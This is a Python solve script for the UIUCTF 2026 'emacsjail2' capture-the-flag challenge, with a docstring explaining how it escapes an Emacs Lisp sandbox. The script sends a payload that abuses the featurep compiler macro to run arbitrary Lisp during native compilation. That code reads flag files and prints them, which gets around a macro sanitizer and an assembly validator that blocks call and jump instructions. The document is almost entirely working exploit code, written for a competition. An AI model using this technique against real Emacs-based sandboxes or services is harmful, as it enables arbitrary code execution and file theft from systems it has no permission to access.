#!/usr/bin/env python3
"""
UIUCTF 2026 - Misc / emacsjail2 (261 pts)
Vulnerabilities:
  1. Incomplete Macro Sanitization:
     - Target attempts to disable macros in byte-compile-initial-macro-environment via (macrop a).
     - Does NOT strip symbol property 'compiler-macro' or set macroexp-inhibit-compiler-macros.
  2. Emacs 30.2 Builtin featurep Compiler Macro:
     - Form: (put 'featurep 'compiler-macro (lambda (form feature &rest _ignore) (if (member feature '('xemacs 'sxemacs 'emacs)) (eval form) form)))
     - Triggers arbitrary Lisp evaluation via (eval form) during native-compile!
  3. Bypassing Zig + Capstone Assembly Validator:
     - Validator disassembles compiled .eln and rejects any CS_GRP_CALL or CS_GRP_JUMP.
     - The compiler macro executes file exfiltration at compile time and simplifies to (lambda () t).
     - Emitted assembly is strictly 'lea, mov, ret' with zero call/jump instructions!
"""

import argparse
import re
import socket
import ssl
import sys

DEFAULT_HOST = "emacsjail2.chal.uiuc.tf"
DEFAULT_PORT = 1337

# One-liner payload triggering the featurep compiler macro at compile time:
# Reads candidate flag paths and prints them via (message "%s" ...) side channel.
PAYLOAD = (
    r"(lambda () (featurep 'emacs (progn (dolist (f '(\"/flag\" \"/flag.txt\" \"/challenge/flag.txt\")) "
    r"(when (file-readable-p f) (message \"%s\" (with-temp-buffer (insert-file-contents f) (buffer-string))))) nil)))"
)


def receive_until(sock: ssl.SSLSocket, marker: bytes) -> bytes:
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def main():
    parser = argparse.ArgumentParser(description="Solve UIUCTF 2026 emacsjail2")
    parser.add_argument("--host", default=DEFAULT_HOST, help="Target host")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Target port")
    args = parser.parse_args()

    print(f"[*] Connecting to {args.host}:{args.port} via TLS...")
    context = ssl.create_default_context()
    try:
        with socket.create_connection((args.host, args.port), timeout=15) as raw_sock:
            with context.wrap_socket(raw_sock, server_hostname=args.host) as sock:
                sock.settimeout(30)
                transcript = bytearray(receive_until(sock, b"Input: "))
                print(transcript.decode("utf-8", "replace"), end="")

                print("[*] Transmitting compiler-macro payload...")
                sock.sendall(PAYLOAD.encode() + b"\n")

                while True:
                    try:
                        chunk = sock.recv(4096)
                        if not chunk:
                            break
                        transcript.extend(chunk)
                    except (socket.timeout, TimeoutError):
                        break

                output = transcript.decode("utf-8", errors="replace")
                print(output)

                match = re.search(r"uiuctf\{[^}]+\}", output)
                if match:
                    print(f"\n[💎] EXPLOIT SUCCESSFUL! FLAG: {match.group(0)}\n")
                    return 0
                else:
                    print("[-] Flag not found in output.", file=sys.stderr)
                    return 1
    except Exception as exc:
        print(f"[-] Exploit failed: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
